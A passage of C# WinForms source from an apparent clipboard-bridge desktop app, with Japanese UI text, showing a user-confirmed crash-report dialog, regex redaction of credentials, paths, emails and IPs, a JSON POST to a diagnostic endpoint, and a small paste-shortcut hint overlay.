                f.Text = "エラー診断レポート"; f.StartPosition = FormStartPosition.CenterParent; f.FormBorderStyle = FormBorderStyle.FixedDialog; f.MaximizeBox = false; f.MinimizeBox = false; f.ShowInTaskbar = false; f.ClientSize = new Size(650, 430); f.Font = Font; f.BackColor = Color.White;
                f.Controls.Add(new Label { Text = "Bridgeは予期しないエラーで終了します。送信する場合は以下の内容を確認してください。", Location = new Point(18, 16), Size = new Size(614, 40) });
                TextBox t = new TextBox { Text = preview, Location = new Point(18, 64), Size = new Size(614, 286), Multiline = true, ReadOnly = true, ScrollBars = ScrollBars.Vertical, WordWrap = true }; f.Controls.Add(t);
                Button send = NewButton("診断レポートを送信", 300, 374, 190, 36, Mint, Ink); send.Click += delegate { f.Tag = "send"; f.Close(); }; f.Controls.Add(send);
                Button skip = NewButton("送信せず終了", 500, 374, 132, 36, Color.FromArgb(239, 243, 249), Ink); skip.DialogResult = DialogResult.Cancel; f.Controls.Add(skip); f.CancelButton = skip;
                f.ShowDialog(this);
                if (Convert.ToString(f.Tag) == "send")
                {
                    try { PostDiagnostic(payload); MessageBox.Show(this, "診断レポートを送信しました。Bridgeを終了します。", "Bridge", MessageBoxButtons.OK, MessageBoxIcon.Information); }
                    catch { MessageBox.Show(this, "診断レポートを送信できませんでした。レポートは保存せずにBridgeを終了します。", "Bridge", MessageBoxButtons.OK, MessageBoxIcon.Warning); }
                }
            }
            Close();
        }

        private static string ScrubDiagnostic(string value)
        {
            if (String.IsNullOrWhiteSpace(value)) return "詳細情報はありません。";
            string s = Regex.Replace(value, @"[\r\n\t]+", " ");
            s = Regex.Replace(s, @"(?i)https?://[^\s/:@]+:[^\s/@]+@", "[認証情報付きURL]");
            s = Regex.Replace(s, @"(?i)\b[A-Z]:[\\/].*$", "[ローカルパスと後続の詳細を省略]");
            s = Regex.Replace(s, @"(?i)\\\\[^\\\s]+\\.*$", "[ネットワークパスと後続の詳細を省略]");
            s = Regex.Replace(s, @"(?i)(?:/sdcard|/storage/emulated/0)/.*$", "[端末パスと後続の詳細を省略]");
            s = Regex.Replace(s, @"(?i)\b[A-Z0-9._%+-]+@[A-Z0-9.-]+\.[A-Z]{2,}\b", "[メールアドレス]");
            s = ScrubIp(s);
            s = Regex.Replace(s, @"(?i)\b(?:Basic|Bearer)\s+[A-Za-z0-9._~+/=-]+", "[認証情報]");
            s = Regex.Replace(s, @"(?i)(?<key>password|passwd|token|secret|api[_-]?key|authorization|credential)\s*[:=]\s*[^\s,;]+", "${key}=[伏字]");
            s = Regex.Replace(s, @"\b[^\\/:*?""<>|\s,;()]+\.[A-Za-z0-9]{1,8}\b", "[ファイル名]");
            if (s.Length > 2000) s = s.Substring(0, 2000) + "…"; return String.IsNullOrWhiteSpace(s) ? "詳細情報はありません。" : s.Trim();
        }

        private static void PostDiagnostic(Dictionary<string, object> payload)
        {
            byte[] body = Encoding.UTF8.GetBytes(new JavaScriptSerializer().Serialize(payload));
            HttpWebRequest request = (HttpWebRequest)WebRequest.Create(DiagnosticEndpoint); request.Method = "POST"; request.ContentType = "application/json; charset=utf-8"; request.Timeout = 15000; request.ReadWriteTimeout = 15000; request.ContentLength = body.Length;
            using (Stream s = request.GetRequestStream()) s.Write(body, 0, body.Length); using (HttpWebResponse response = (HttpWebResponse)request.GetResponse()) { if ((int)response.StatusCode < 200 || (int)response.StatusCode >= 300) throw new WebException("診断レポートの送信に失敗しました。"); }
        }

        private string ReadText(Control c)
        {
            if (c.InvokeRequired) return Convert.ToString(c.Invoke(new Func<string>(delegate { return c.Text; }))); return c.Text;
        }
        private string ReadCombo(ComboBox c) { if (c.InvokeRequired) return Convert.ToString(c.Invoke(new Func<string>(delegate { return Convert.ToString(c.SelectedItem); }))); return Convert.ToString(c.SelectedItem); }
        private bool ReadChecked(CheckBox c) { if (c.InvokeRequired) return Convert.ToBoolean(c.Invoke(new Func<bool>(delegate { return c.Checked; }))); return c.Checked; }
    }

    internal sealed class HintForm : Form
    {
        internal HintForm()
        {
            FormBorderStyle = FormBorderStyle.None; StartPosition = FormStartPosition.Manual; ShowInTaskbar = false; TopMost = false; BackColor = Color.FromArgb(233, 247, 244); Opacity = 0.94; Size = new Size(294, 42);
            Controls.Add(new Label { Text = "PC→スマホへ貼り付け: Alt+V", ForeColor = Color.FromArgb(31, 48, 75), Font = new Font("Meiryo UI", 9F, FontStyle.Bold), TextAlign = ContentAlignment.MiddleCenter, Dock = DockStyle.Fill });
        }
        protected override bool ShowWithoutActivation { get { return true; } }
        protected override CreateParams CreateParams { get { CreateParams p = base.CreateParams; p.ExStyle |= 0x08000000 | 0x00000080 | 0x00000020; return p; } }
    }
}
